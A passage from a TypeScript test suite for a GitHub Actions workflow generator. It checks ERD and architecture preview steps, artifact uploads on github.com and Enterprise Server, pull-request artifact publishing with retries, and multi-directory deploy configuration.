    expect(start).toBeGreaterThanOrEqual(0);
    expect(end).toBeGreaterThan(start);
    const beforeHeadConfig = buildStep.slice(
      0,
      buildStep.indexOf('head_config="$GITHUB_WORKSPACE'),
    );
    expect(beforeHeadConfig).not.toContain('cd "$GITHUB_WORKSPACE/$APP_DIR"');
    expect(buildStep.match(/cd "\$GITHUB_WORKSPACE\/\$APP_DIR" \|\| exit 1/g)).toHaveLength(1);
    expect(buildStep).not.toContain('cd "$GITHUB_WORKSPACE/$APP_DIR"\n            run_head_node');
    expect(buildStep).not.toContain(
      'cd "$GITHUB_WORKSPACE/$APP_DIR"\n              case "__PACKAGE_MANAGER__"',
    );
    expect(buildStep).not.toContain('cd "$GITHUB_WORKSPACE/$APP_DIR"\n            TAILOR_DTS_PATH');
    expect(buildStep).not.toContain(
      'cd "$GITHUB_WORKSPACE/$APP_DIR"\n            run_tailor_cli tailordb erd diff',
    );
    expect(buildStep).toContain('run_head_tailor_cli_bin "$GITHUB_WORKSPACE" tailordb erd diff');
  });

  test("treats missing ERD preview configs as empty diff sides", () => {
    const { content } = renderBranchWorkflow({
      ...branchBase,
      erdPreview: { namespaces: ["tailordb"] },
    });
    const start = content.indexOf("id: tailor-build-erd-preview");
    const end = content.indexOf("id: tailor-upload-erd-viewer");
    const buildStep = content.slice(start, end);

    expect(start).toBeGreaterThanOrEqual(0);
    expect(end).toBeGreaterThan(start);
    expect(buildStep).toContain('if [ ! -f "$head_config" ]; then');
    expect(buildStep).toContain("Head ERD config not found; rendering base objects as removed.");
    expect(buildStep).toContain('if [ ! -f "$base_config" ]; then');
    expect(buildStep).toContain("Base ERD config not found; rendering current objects as added.");
  });

  test("passes the package manager to the setup action", () => {
    expect(renderBranchWorkflow(branchBase).content).toContain("package-manager: pnpm");
    expect(renderBranchWorkflow({ ...branchBase, packageManager: "npm" }).content).toContain(
      "package-manager: npm",
    );
    expect(renderBranchWorkflow({ ...branchBase, packageManager: "bun" }).content).toContain(
      "package-manager: bun",
    );
    expect(renderBranchWorkflow({ ...branchBase, packageManager: "yarn" }).content).toContain(
      "package-manager: yarn",
    );
  });

  test("calls the generate-check composite action instead of inlining the diff check", () => {
    const { content } = renderBranchWorkflow(branchBase);
    expect(content).toContain("uses: tailor-platform/actions/generate-check@");
    expect(content).not.toContain("git add -A");
    expect(content).not.toContain("tailor generate");
  });

  test("includes change detection + working-directory only when dir != '.'", () => {
    const plain = renderBranchWorkflow(branchBase).content;
    expect(plain).not.toContain("path-patterns:");
    expect(plain).not.toContain("working-directory:");

    const scoped = renderBranchWorkflow({ ...branchBase, workingDirectory: "apps/foo" }).content;
    expect(scoped).not.toMatch(NO_MARKER);
    expect(scoped).toContain("path-patterns: |\n            apps/foo/**\n");
    // Install, drift-check, and notify run at the repo root — no working-directory.
    // plan job: generate-check + plan; deploy job: deploy action.
    expect(scoped.match(/working-directory: apps\/foo/g)).toHaveLength(3);
    expect(() => parseYAML(scoped)).not.toThrow();
  });

  test("defaults the environment to the passed environment value", () => {
    const { content } = renderBranchWorkflow({ ...branchBase, environment: "staging" });
    expect(content).not.toMatch(NO_MARKER);
    expect(content).toContain("environment: staging");
  });

  test.each(["pnpm", "yarn", "npm", "bun"] as const)(
    "delegates setup to the composite action and passes packageManager=%s",
    (pm) => {
      const { content } = renderBranchWorkflow({ ...branchBase, packageManager: pm });
      expect(content).toContain("uses: tailor-platform/actions/setup@");
      expect(content).toContain(`package-manager: ${pm}`);
    },
  );

  test("generatedIds list the managed jobs and steps", () => {
    const { generatedIds } = renderBranchWorkflow(branchBase);
    expect(generatedIds).toContain("tailor-plan");
    expect(generatedIds).toContain("tailor-plan/tailor-setup");
    expect(generatedIds).toContain("tailor-plan/tailor-generate-check");
    expect(generatedIds).toContain("tailor-deploy/tailor-setup");
    expect(generatedIds).toContain("tailor-deploy/tailor-apply");
    expect(generatedIds).not.toContain("tailor-plan/tailor-generate");
  });

  test("preserves $ characters in values", () => {
    const { content } = renderBranchWorkflow({ ...branchBase, workingDirectory: "apps/a$&b" });
    expect(content).toContain("working-directory: apps/a$&b");
  });
});

describe("ERD preview artifacts per GitHub host", () => {
  const erdPreview = { namespaces: ["tailordb"] };
  const stepOf = (content: string, job: string, id: string) =>
    (parseYAML(content) as GeneratedWorkflow).jobs[job]?.steps.find((step) => step.id === id);
  const uploadOf = (content: string) =>
    stepOf(content, "tailor-erd-preview", "tailor-upload-erd-viewer");
  const commentNeedsOf = (content: string) =>
    (parseYAML(content) as { jobs: Record<string, { needs?: unknown }> }).jobs[
      "tailor-erd-preview-comment"
    ]?.needs;
  const commentPermissionsOf = (content: string) =>
    (parseYAML(content) as { jobs: Record<string, { permissions?: unknown }> }).jobs[
      "tailor-erd-preview-comment"
    ]?.permissions;

  const runComment = (
    content: string,
    serverUrl: string,
    listedArtifacts: string,
    namespaces = JSON.stringify(erdPreview.namespaces),
    prArtifacts: Omit<FakeGhOptions, "serverUrl" | "listedArtifacts"> = {},
  ) =>
    runWithFakeGh(
      content,
      "tailor-erd-preview-comment",
      "tailor-comment-erd-preview",
      {
        "github.token": "test-token",
        "github.repository": "acme/widgets",
        "github.run_id": "99",
        "github.event.pull_request.number": "7",
        "github.event.pull_request.base.ref": "main",
        "github.event.pull_request.head.sha": "head-sha",
        "needs.tailor-erd-preview-matrix.outputs.namespaces": namespaces,
      },
      {
        ...prArtifacts,
        serverUrl,
        listedArtifacts,
        files: Object.fromEntries(
          Object.entries(prArtifacts.files ?? {}).map(([name, text]) => [
            `tailor-erd/artifacts/${name}`,
            text,
          ]),
        ),
      },
    );

  test("on github.com, uploads each viewer unzipped and links its artifact", () => {
    const { content } = renderBranchWorkflow({ ...branchBase, erdPreview });

    expect(uploadOf(content)?.uses).toBe(UPLOAD_ARTIFACT_GITHUB_COM);
    expect(uploadOf(content)?.with).toMatchObject({ archive: false });
    expect(commentPermissionsOf(content)).toEqual({ actions: "read", "pull-requests": "write" });
    expect(commentNeedsOf(content)).toBe("tailor-erd-preview");
    expect(
      stepOf(content, "tailor-erd-preview-comment", "tailor-comment-erd-preview")?.env,
    ).not.toHaveProperty("NAMESPACES");

    const { calls, body } = runComment(
      content,
      "https://github.com",
      "tailordb-viewer.html\t123\n",
    );
    expect(new Set(calls)).toEqual(new Set(["github.com test-token"]));
    expect(body).toContain(
      "[tailordb-viewer.html](https://github.com/acme/widgets/actions/runs/99/artifacts/123)",
    );
  });

  test("on GitHub Enterprise Server, uploads with upload-artifact v3 and names the viewers before the run lists its artifacts", () => {
    const { content } = renderBranchWorkflow({ ...branchBase, erdPreview, ghes: true });
    const dotcomUpload = uploadOf(renderBranchWorkflow({ ...branchBase, erdPreview }).content);
    const { archive, ...dotcomInputs } = (dotcomUpload?.with ?? {}) as Record<string, unknown>;

    expect(archive).toBe(false);
    expect(uploadOf(content)?.uses).toBe(UPLOAD_ARTIFACT_V3);
    expect(uploadOf(content)?.with).toEqual(dotcomInputs);
    expect(commentPermissionsOf(content)).toEqual({ "pull-requests": "write" });
    expect(commentNeedsOf(content)).toEqual(["tailor-erd-preview-matrix", "tailor-erd-preview"]);

    const { calls, body } = runComment(content, "https://ghes.example.com", "");
    expect(new Set(calls)).toEqual(new Set(["ghes.example.com test-token"]));
    expect(body).toContain("https://ghes.example.com/acme/widgets/actions/runs/99)");
    expect(body).toContain("- **tailordb viewer**: `tailordb-viewer.html`");
    expect(body).not.toContain("/artifacts/");
  });

  test("fails rather than commenting without viewers when they cannot be listed", () => {
    const { content } = renderBranchWorkflow({ ...branchBase, erdPreview, ghes: true });

    expect(() => runComment(content, "https://ghes.example.com", "", "not json")).toThrow(
      /Command failed/,
    );
  });

  test.each(["ghes", "prArtifacts"] as const)(
    "renders the default workflow when %s is false",
    (option) => {
      expect(renderBranchWorkflow({ ...branchBase, erdPreview, [option]: false })).toEqual(
        renderBranchWorkflow({ ...branchBase, erdPreview }),
      );
    },
  );

  test("renders the default workflow when ghes is set without erdPreview", () => {
    expect(renderBranchWorkflow({ ...branchBase, ghes: true })).toEqual(
      renderBranchWorkflow(branchBase),
    );
  });

  test("with prArtifacts and no erdPreview, only publishes the plan and keeps one plan comment", () => {
    const planStep = (workflow: GeneratedWorkflow) => {
      const step = workflow.jobs["tailor-plan"]?.steps.find(({ id }) => id === "tailor-plan");
      if (!step) throw new Error("no tailor-plan step");
      return step;
    };
    const baseRender = renderBranchWorkflow(branchBase);
    const publishedRender = renderBranchWorkflow({ ...branchBase, prArtifacts: true });
    const base = parseYAML(baseRender.content) as GeneratedWorkflow;
    const published = parseYAML(publishedRender.content) as GeneratedWorkflow;

    const {
      "pr-artifact": prArtifact,
      sticky,
      ...inputs
    } = planStep(published).with as Record<string, unknown>;

    expect({ prArtifact, sticky }).toEqual({ prArtifact: "true", sticky: "true" });
    planStep(published).with = inputs;
    expect(published).toEqual(base);
    expect(publishedRender.generatedIds).toEqual(baseRender.generatedIds);
  });

  describe("with prArtifacts", () => {
    const diff = {
      namespace: "tailordb",
      baseRevision: "base",
      headRevision: "head",
      changed: true,
      summary: { added: 1, changed: 0, removed: 1 },
      changes: [
        { action: "added", entity: "table", path: "Tag", detail: "Table added" },
        { action: "removed", entity: "column", path: "Task.a|b", detail: "Column\nremoved" },
      ],
    };
    const files = {
      "tailordb-viewer.html": "<html>viewer</html>",
      "tailordb-diff.json": JSON.stringify(diff),
    };
    const { content } = renderBranchWorkflow({ ...branchBase, erdPreview, prArtifacts: true });
    const publish = (options: Parameters<typeof runComment>[4] = {}) =>
      runComment(content, "https://github.com", "tailordb-viewer.html\t123\n", undefined, {
        files,
        ...options,
      });
    const viewerLine = (body: string) =>
      body.split("\n").find((l) => l.includes("tailordb viewer"));

    test("publishes each viewer and a summary of its diff for the head commit, and links them", () => {
      const { puts, body } = publish();

      expect(
        puts.map(({ endpoint, payload }) => [endpoint, payload.type, payload.commit_oid]),
      ).toEqual([
        [
          "repos/acme/widgets/pulls/7/artifacts/erd-viewer%20my-app%20tailordb",
          "embedded_html",
          "head-sha",
        ],
        [
          "repos/acme/widgets/pulls/7/artifacts/erd-summary%20my-app%20tailordb",
          "generic",
          "head-sha",
        ],
      ]);
      expect(puts[0]?.payload.body).toBe(files["tailordb-viewer.html"]);
      expect(puts[1]?.payload.body).toBe(
        [
          "## TailorDB ERD diff: tailordb (my-app)",
          "",
          "Compared with base branch `main`.",
          "",
          "| Added | Changed | Removed |",
          "| ---: | ---: | ---: |",
          "| 1 | 0 | 1 |",
          "",
          "| Action | Entity | Path | Detail |",
          "| --- | --- | --- | --- |",
          "| added | table | `Tag` | Table added |",
          "| removed | column | `Task.a\\|b` | Column removed |",
          "",
        ].join("\n"),
      );
      expect(viewerLine(body)).toBe(
        "- **tailordb viewer**: [tailordb-viewer.html](https://github.com/acme/widgets/actions/runs/99/artifacts/123)" +
          " · Pull request artifacts: [viewer](https://github.com/acme/widgets/pull/7/artifacts/1)," +
          " [summary](https://github.com/acme/widgets/pull/7/artifacts/2)",
      );
    });

    test("summarizes a namespace without changes", () => {
      const { puts } = publish({
        files: { ...files, "tailordb-diff.json": JSON.stringify({ ...diff, changed: false }) },
      });

      expect(puts[1]?.payload.body).toBe(
        "## TailorDB ERD diff: tailordb (my-app)\n\nCompared with base branch `main`.\n\nNo schema changes.\n",
      );
    });

    test("retries a publish that fails", () => {
      const { puts, body, sleeps } = publish({ putFailures: 2 });

      expect(sleeps).toEqual(["5", "5"]);
      expect(puts.map(({ payload }) => payload.type)).toEqual(["embedded_html", "generic"]);
      expect(body).toContain("[summary](https://github.com/acme/widgets/pull/7/artifacts/2)");
    });

    test.each([
      {
        when: "every attempt fails",
        options: { putFailures: 99 },
        sleeps: ["5", "5", "5", "5"],
        published: [],
        failed: "viewer and summary",
        note: "viewer and summary not published, see the workflow run",
      },
      {
        when: "the run's files did not download",
        options: { files: {} },
        sleeps: [],
        published: [],
        failed: "viewer and summary",
        note: "viewer and summary not published, see the workflow run",
      },
      {
        when: "only the summary fails",
        options: { reject: "erd-summary" },
        sleeps: ["5", "5"],
        published: ["embedded_html"],
        failed: "summary",
        note: "[viewer](https://github.com/acme/widgets/pull/7/artifacts/1); summary not published, see the workflow run",
      },
    ])("warns and still comments when $when", ({ options, sleeps, published, failed, note }) => {
      const result = publish(options);

      expect(result.sleeps).toEqual(sleeps);
      expect(result.puts.map(({ payload }) => payload.type)).toEqual(published);
      expect(result.stdout).toContain(
        `::warning::Could not publish the tailordb ERD ${failed} to the pull request's Artifacts tab.`,
      );
      expect(viewerLine(result.body)).toBe(
        "- **tailordb viewer**: [tailordb-viewer.html](https://github.com/acme/widgets/actions/runs/99/artifacts/123)" +
          ` · Pull request artifacts: ${note}`,
      );
    });

    test("notes each namespace's artifacts on its own viewer line", () => {
      const { body } = runComment(
        content,
        "https://github.com",
        "tailordb-viewer.html\t123\nother-viewer.html\t124\n",
        JSON.stringify(["tailordb", "other"]),
        { files },
      );

      expect(body.split("\n").find((l) => l.includes("other viewer"))).toMatch(
        /\/artifacts\/124\) · Pull request artifacts: viewer and summary not published, see the workflow run$/,
      );
    });

    test("publishes nothing for a stale head", () => {
      const { puts, body } = publish({ heads: ["newer-sha"] });

      expect(puts).toEqual([]);
      expect(body).toBe("");
    });

    test("stops publishing and leaves the comment to the newer run once the head moves on", () => {
      const { puts, body, stdout } = publish({ heads: ["head-sha", "head-sha", "newer-sha"] });

      expect(puts.map(({ payload }) => payload.type)).toEqual(["embedded_html"]);
      expect(stdout).toContain(
        "Skipping stale pull request artifacts for head-sha; current head is newer-sha.",
      );
      expect(body).toBe("");
    });

    test("downloads the viewers and diffs in the comment job", () => {
      const workflow = parseYAML(content) as GeneratedWorkflow & {
        jobs: Record<string, { needs?: unknown; concurrency?: unknown }>;
      };
      const comment = workflow.jobs["tailor-erd-preview-comment"];
      expect(comment?.needs).toEqual(["tailor-erd-preview-matrix", "tailor-erd-preview"]);
      expect(comment).not.toHaveProperty("concurrency");
      expect(commentPermissionsOf(content)).toEqual({ actions: "read", "pull-requests": "write" });
      expect(
        ["tailor-download-erd-viewers", "tailor-download-erd-diffs"].map((id) => {
          const step = stepOf(content, "tailor-erd-preview-comment", id);
          return [step?.uses, step?.["continue-on-error"], step?.with];
        }),
      ).toEqual(
        ["*-viewer.html", "*-diff.json"].map((pattern) => [
          DOWNLOAD_ARTIFACT,
          true,
          { pattern, path: "${{ runner.temp }}/tailor-erd/artifacts", "merge-multiple": true },
        ]),
      );
      const diffUpload = stepOf(content, "tailor-erd-preview", "tailor-upload-erd-diff");
      expect(diffUpload?.["continue-on-error"]).toBe(true);
      expect(diffUpload?.with).toEqual({
        ...(uploadOf(content)?.with as Record<string, unknown>),
        name: "${{ matrix.namespace }}-diff.json",
        path: "${{ runner.temp }}/tailor-erd/preview/${{ matrix.namespace }}-diff.json",
      });
      expect(content).toContain(
        'diff_args+=(--output-json "$preview_output/$NAMESPACE-diff.json")',
      );
    });
  });

  test("keeps the GitHub Enterprise Server upload-artifact pin out of Renovate's updates", () => {
    const manager = RENOVATE_MANAGERS.find((m) =>
      m.managerFilePatterns.some((p) => p.includes("ya?ml")),
    );
    const updatable = (source: string) =>
      [...source.matchAll(new RegExp(manager!.matchStrings[0]!, "g"))]
        .filter((match) => match.groups?.depName === "actions/upload-artifact")
        .map((match) => match.groups?.currentValue);

    expect(updatable(renderBranchWorkflow({ ...branchBase, erdPreview }).content)).toEqual([
      UPLOAD_ARTIFACT_GITHUB_COM_VERSION,
    ]);
    expect(updatable(BRANCH_TEMPLATE)).toEqual([
      UPLOAD_ARTIFACT_GITHUB_COM_VERSION,
      UPLOAD_ARTIFACT_GITHUB_COM_VERSION,
      UPLOAD_ARTIFACT_GITHUB_COM_VERSION,
    ]);
    expect(
      updatable(renderBranchWorkflow({ ...branchBase, erdPreview, ghes: true }).content),
    ).toEqual([]);
  });
});

describe("architecture preview", () => {
  type Job = {
    if?: string;
    needs?: unknown;
    permissions?: unknown;
    steps: Array<Record<string, unknown>>;
  };
  const jobsOf = (content: string) => (parseYAML(content) as { jobs: Record<string, Job> }).jobs;
  const exportStepsOf = (content: string) => {
    const steps = jobsOf(content)["tailor-architecture-preview"]?.steps ?? [];
    return steps
      .filter((step) => String(step.id).startsWith("tailor-export-architecture"))
      .map((step) => [step.id, step.run, step["working-directory"]]);
  };
  const publish = (content: string, options: FakeGhOptions = {}) =>
    runWithFakeGh(
      content,
      "tailor-architecture-preview-publish",
      "tailor-publish-architecture-preview",
      {
        "github.token": "test-token",
        "github.repository": "acme/widgets",
        "github.event.pull_request.number": "7",
        "github.event.pull_request.head.sha": "head-sha",
      },
      options,
    );
  const published = (result: ReturnType<typeof publish>) =>
    result.puts.map(({ endpoint, payload }) => [
      endpoint,
      payload.type,
      payload.commit_oid,
      payload.body,
    ]);

  test("exports the viewer without write access and publishes it from a job that runs no pull request code", () => {
    const { content } = renderBranchWorkflow({ ...branchBase, architecturePreview: true });
    const jobs = jobsOf(content);
    const exportJob = jobs["tailor-architecture-preview"];
    const publishJob = jobs["tailor-architecture-preview-publish"];

    expect(exportJob?.if).toBe(
      "github.event_name == 'pull_request' && github.event.pull_request.head.repo.full_name == github.repository",
    );
    expect(exportJob?.permissions).toEqual({ contents: "read" });
    expect(exportStepsOf(content)).toEqual([
      [
        "tailor-export-architecture",
        'pnpm exec tailor architecture export --html --output "$RUNNER_TEMP/tailor-architecture/root.html"',
        undefined,
      ],
    ]);
    const upload = exportJob?.steps.find(
      (step) => step.id === "tailor-upload-architecture-viewers",
    );
    expect([upload?.uses, upload?.with]).toEqual([
      UPLOAD_ARTIFACT_GITHUB_COM,
      {
        name: "architecture-viewers",
        path: "${{ runner.temp }}/tailor-architecture",
        "if-no-files-found": "error",
        "retention-days": 1,
      },
    ]);

    expect(publishJob?.needs).toBe("tailor-architecture-preview");
    expect(publishJob?.if).toBe(
      "github.event_name == 'pull_request' && github.event.pull_request.head.repo.full_name == github.repository",
    );
    expect(publishJob?.permissions).toEqual({ "pull-requests": "write" });
    expect(
      publishJob?.steps.map((step) => [step.id, step.uses, step["continue-on-error"], step.with]),
    ).toEqual([
      [
        "tailor-download-architecture-viewers",
        DOWNLOAD_ARTIFACT,
        true,
        { name: "architecture-viewers", path: "${{ runner.temp }}/tailor-architecture" },
      ],
      ["tailor-publish-architecture-preview", undefined, undefined, undefined],
    ]);
    expect(jobs["tailor-result"]?.needs).toEqual(
      expect.arrayContaining([
        "tailor-architecture-preview",
        "tailor-architecture-preview-publish",
      ]),
    );

    const result = publish(content, {
      files: { "tailor-architecture/root.html": "<html>architecture</html>" },
    });
    expect(published(result)).toEqual([
      [
        "repos/acme/widgets/pulls/7/artifacts/architecture%20my-app",
        "embedded_html",
        "head-sha",
        "<html>architecture</html>",
      ],
    ]);
    expect(result.stdout).toContain(
      "Published architecture my-app: https://github.com/acme/widgets/pull/7/artifacts/1",
    );
    expect(new Set(result.calls)).toEqual(new Set(["github.com test-token"]));
  });

  test("exports and publishes one viewer per app, named after its directory", () => {
    const { content } = renderBranchWorkflow({
      ...branchBase,
      apps: [{ dir: "apps/erp" }, { dir: "_legacy_" }],
      architecturePreview: true,
    });

    expect(exportStepsOf(content)).toEqual([
      [
        "tailor-export-architecture-apps-erp",
        'pnpm exec tailor architecture export --html --output "$RUNNER_TEMP/tailor-architecture/apps-erp.html"',
        "apps/erp",
      ],
      [
        "tailor-export-architecture--legacy-",
        'pnpm exec tailor architecture export --html --output "$RUNNER_TEMP/tailor-architecture/-legacy-.html"',
        "_legacy_",
      ],
    ]);
    const result = publish(content, {
      files: {
        "tailor-architecture/apps-erp.html": "<html>erp</html>",
        "tailor-architecture/-legacy-.html": "<html>legacy</html>",
      },
      reject: "apps-erp",
    });
    expect(published(result)).toEqual([
      [
        "repos/acme/widgets/pulls/7/artifacts/architecture%20-legacy-%20my-app",
        "embedded_html",
        "head-sha",
        "<html>legacy</html>",
      ],
    ]);
    expect(result.stdout).toContain(
      "::warning::Could not publish architecture apps-erp my-app to the pull request's Artifacts tab.",
    );
  });

  test("warns and passes when the viewer did not download", () => {
    const result = publish(
      renderBranchWorkflow({ ...branchBase, architecturePreview: true }).content,
      { files: {} },
    );

    expect(result.puts).toEqual([]);
    expect(result.stdout).toContain(
      "::warning::Could not publish architecture my-app to the pull request's Artifacts tab.",
    );
  });

  test("runs the export on changes to the app, skipping label events and fork pull requests", () => {
    const { content } = renderBranchWorkflow({
      ...branchBase,
      workingDirectory: "apps/backend",
      erdPreview: { namespaces: ["tailordb"] },
      architecturePreview: true,
      migrationTest: { label: "tailor:migration-test" },
    });
    const jobs = jobsOf(content);

    expect([
      jobs["tailor-architecture-preview"]?.needs,
      jobs["tailor-architecture-preview"]?.if,
      jobs["tailor-architecture-preview"]?.steps[0]?.id,
    ]).toEqual([
      "tailor-changes",
      [
        "!cancelled() && (",
        "  needs.tailor-changes.result != 'success' ||",
        "  needs.tailor-changes.outputs.relevant == 'true'",
        ") && (",
        "  (github.event_name == 'pull_request' && github.event.action != 'labeled') && github.event.pull_request.head.repo.full_name == github.repository",
        ")",
      ].join("\n"),
      "tailor-changes-guard",
    ]);
    expect(exportStepsOf(content)?.[0]?.[2]).toBe("apps/backend");
  });

  test("renders the default workflow when architecturePreview is false", () => {
    expect(renderBranchWorkflow({ ...branchBase, architecturePreview: false })).toEqual(
      renderBranchWorkflow(branchBase),
    );
  });
});

test("makes a deploy wait for another run's deploy lock", () => {
  const { content } = renderBranchWorkflow(branchBase);
  const { jobs } = parseYAML(content) as GeneratedWorkflow;
  const envOf = (job: string, id: string) => jobs[job]?.steps.find((step) => step.id === id)?.env;

  expect(envOf("tailor-deploy", "tailor-apply")).toEqual({ TAILOR_DEPLOY_LOCK_WAIT_TIMEOUT: "5m" });
  expect(envOf("tailor-plan", "tailor-plan")).toBeUndefined();
});

describe("multi-directory branch workflow", () => {
  const apps = [{ dir: "apps/erp/backend" }, { dir: "apps/users/backend" }];

  test("plans all configs in one run from the repository root", () => {
    const { content } = renderBranchWorkflow({ ...branchBase, apps });
    const plan = (parseYAML(content) as GeneratedWorkflow).jobs["tailor-plan"]?.steps.find(
      (step) => step.id === "tailor-plan",
    );

    expect(plan?.env).toEqual({
      TAILOR_CONFIG_PATH: "apps/erp/backend/tailor.config.ts,apps/users/backend/tailor.config.ts",
    });
    expect(plan?.with).not.toHaveProperty("working-directory");
  });

  test("deploys all configs in one run from the repository root", () => {
    const { content } = renderBranchWorkflow({ ...branchBase, apps });
    const apply = (parseYAML(content) as GeneratedWorkflow).jobs["tailor-deploy"]?.steps.find(
      (step) => step.id === "tailor-apply",
    );

    expect(apply?.env).toEqual({
      TAILOR_CONFIG_PATH: "apps/erp/backend/tailor.config.ts,apps/users/backend/tailor.config.ts",
      TAILOR_DEPLOY_LOCK_WAIT_TIMEOUT: "5m",
    });
    expect(apply?.with).not.toHaveProperty("working-directory");
  });

  test("checks generated files in each app directory with a step named after the directory", () => {
    const { content, generatedIds } = renderBranchWorkflow({ ...branchBase, apps });
    const checks = (parseYAML(content) as GeneratedWorkflow).jobs["tailor-plan"]?.steps.filter(
      (step) => String(step.id).startsWith("tailor-generate-check"),
    );

    expect(
      checks?.map((step) => [step.id, (step.with as Record<string, string>)["working-directory"]]),
    ).toEqual([
      ["tailor-generate-check-apps-erp-backend", "apps/erp/backend"],
      ["tailor-generate-check-apps-users-backend", "apps/users/backend"],
    ]);
    expect(generatedIds).toEqual(
      expect.arrayContaining([
        "tailor-plan/tailor-generate-check-apps-erp-backend",
        "tailor-plan/tailor-generate-check-apps-users-backend",
      ]),
    );
    expect(generatedIds).not.toContain("tailor-plan/tailor-generate-check");
  });

  test("validates seeds and checks migration drift only in the app directories that use them", () => {
    const { content, generatedIds } = renderBranchWorkflow({
      ...branchBase,
      apps: [
        { dir: "apps/erp/backend", seedValidate: true },
        { dir: "apps/users/backend", migrationDriftCheck: true },
      ],
    });
    const steps = (parseYAML(content) as GeneratedWorkflow).jobs["tailor-plan"]?.steps ?? [];
    const workingDirOf = (id: string) =>
      (steps.find((step) => step.id === id)?.["working-directory"] ??
        (steps.find((step) => step.id === id)?.with as Record<string, string> | undefined)?.[
          "working-directory"
        ]) as string | undefined;

    expect(workingDirOf("tailor-seed-validate-apps-erp-backend")).toBe("apps/erp/backend");
    expect(steps.find((step) => step.id === "tailor-seed-validate-apps-erp-backend")?.run).toBe(
      "pnpm exec tailor seed validate --no-base=false --upsert=false",
    );
    expect(workingDirOf("tailor-migration-drift-check-apps-users-backend")).toBe(
      "apps/users/backend",
    );
    expect(generatedIds).toEqual(
      expect.arrayContaining([
        "tailor-plan/tailor-seed-validate-apps-erp-backend",
        "tailor-plan/tailor-migration-drift-check-apps-users-backend",
      ]),
    );
    expect(
      generatedIds.filter((id) => /seed-validate|migration-drift-check/.test(id)),
    ).toHaveLength(2);
  });
});

describe("ERD preview steps", () => {
  let workDir: string;

  aroundEach(async (runTest) => {
    using tmp = tempDir("erd-matrix-");
    workDir = tmp.dir;
    await runTest();
  });

  const writeLockAt = (dir: string, inputs: Record<string, unknown>): void => {
    fs.mkdirSync(path.join(workDir, dir, ".github"), { recursive: true });
    fs.writeFileSync(
      path.join(workDir, dir, ".github/tailor.lock"),
      JSON.stringify({
        version: LOCK_VERSION,
        targets: [
          { kind: "branch", workspaceName: "erp", inputs: { erdPreview: true, ...inputs } },
        ],
      }),
    );
  };

  const runStep = (
    params: RenderBranchParams,
    jobId: string,
    stepId: string,
  ): Record<string, string> => {
    const { content } = renderBranchWorkflow(params);
    const step = (parseYAML(content) as GeneratedWorkflow).jobs[jobId]?.steps.find(
      (candidate) => candidate.id === stepId,
    );
    const outputFile = path.join(workDir, "github-output");
    fs.writeFileSync(outputFile, "");
    execFileSync("bash", ["-c", String(step?.run)], {
      cwd: workDir,
      env: {
        ...process.env,
        ...(step?.env as Record<string, string>),
        GITHUB_OUTPUT: outputFile,
      },
    });
    return Object.fromEntries(
      fs
        .readFileSync(outputFile, "utf-8")
        .trim()
        .split("\n")
        .map((entry) => [entry.slice(0, entry.indexOf("=")), entry.slice(entry.indexOf("=") + 1)]),
    );
  };

  const runMatrix = (): Record<string, string> =>
    runStep(
      { ...branchBase, workspaceName: "erp", erdPreview: { namespaces: ["erp"] } },
      "tailor-erd-preview-matrix",
      "tailor-erd-preview-matrix",
    );

  test("maps each namespace to the app directory that owns it on each side", () => {
    writeLockAt(".", {
      dir: ".",
      erdNamespaces: ["erp", "users"],
      apps: [
        { dir: "apps/erp/backend", erdNamespaces: ["erp"] },
        { dir: "apps/users/backend", erdNamespaces: ["users"] },
      ],
    });
    writeLockAt(".tailor-erd-base", { dir: "apps/erp/backend", erdNamespaces: ["erp"] });

    const outputs = runMatrix();

    expect(JSON.parse(outputs.namespaces ?? "")).toEqual(["erp", "users"]);
    expect(JSON.parse(outputs["app-dirs"] ?? "")).toEqual({
      erp: "apps/erp/backend",
      users: "apps/users/backend",
    });
    expect(JSON.parse(outputs["base-app-dirs"] ?? "")).toEqual({
      erp: "apps/erp/backend",
      users: "apps/erp/backend",
    });
  });

  test("exports the base side from the head owner when the base branch has no setup target yet", () => {
    writeLockAt(".", {
      dir: ".",
      erdNamespaces: ["erp", "users"],
      apps: [
        { dir: "apps/erp/backend", erdNamespaces: ["erp"] },
        { dir: "apps/users/backend", erdNamespaces: ["users"] },
      ],
    });

    const outputs = runMatrix();

    expect(JSON.parse(outputs["base-app-dirs"] ?? "")).toEqual({
      erp: "apps/erp/backend",
      users: "apps/users/backend",
    });
  });

  test("maps every namespace of a single-directory target to that directory", () => {
    writeLockAt(".", { dir: "apps/backend", erdNamespaces: ["main", "audit"] });
    writeLockAt(".tailor-erd-base", { dir: "backend", erdNamespaces: ["main"] });

    const outputs = runMatrix();

    expect(JSON.parse(outputs["app-dirs"] ?? "")).toEqual({
      audit: "apps/backend",
      main: "apps/backend",
    });
    expect(JSON.parse(outputs["base-app-dirs"] ?? "")).toEqual({
      audit: "backend",
      main: "backend",
    });
  });

  test.each(LOCKFILES)(
    "detects the base package manager from %s over a different head",
    (lockfile, expected) => {
      fs.mkdirSync(path.join(workDir, ".tailor-erd-base"), { recursive: true });
      fs.writeFileSync(path.join(workDir, ".tailor-erd-base", lockfile), "");

      const outputs = runStep(
        {
          ...branchBase,
          packageManager: expected === "npm" ? "pnpm" : "npm",
          erdPreview: { namespaces: ["main"] },
        },
        "tailor-erd-preview",
        "tailor-detect-base-package-manager",
      );

      expect(outputs["package-manager"]).toBe(expected);
    },
  );

  const FAKE_NPM = `#!/usr/bin/env bash
set -euo pipefail
[ "$1 $2 $3" = "install --global --prefix" ]
case "$5" in corepack@*) ;; *) exit 1 ;; esac
bin_dir=$4/bin
if [ "$RUNNER_OS" = Windows ]; then bin_dir=$4; fi
mkdir -p "$bin_dir"
for bin in pnpm pnpx yarn yarnpkg; do : > "$bin_dir/$bin"; done
cat > "$bin_dir/corepack" <<'COREPACK'
#!/usr/bin/env bash
set -euo pipefail
[ "$#" -eq 4 ]
[ "$1 $2 $4" = "enable --install-directory yarn" ]
: > "$3/yarn"
: > "$3/yarnpkg"
COREPACK
chmod +x "$bin_dir/corepack"
`;

  test.each(["Linux", "Windows"])(
    "puts only Corepack's yarn shims on PATH for a yarn base on %s",
    (runnerOs) => {
      const fakeBin = path.join(workDir, "fake-bin");
      const runnerTemp = path.join(workDir, "runner-temp");
      const githubPath = path.join(workDir, "github-path");
      fs.mkdirSync(fakeBin);
      fs.mkdirSync(runnerTemp);
      fs.mkdirSync(path.join(workDir, ".tailor-erd-base"));
      fs.writeFileSync(githubPath, "");
      fs.writeFileSync(path.join(fakeBin, "npm"), FAKE_NPM, { mode: 0o755 });
      fs.writeFileSync(path.join(fakeBin, "corepack"), "#!/bin/sh\nexit 1\n", { mode: 0o755 });
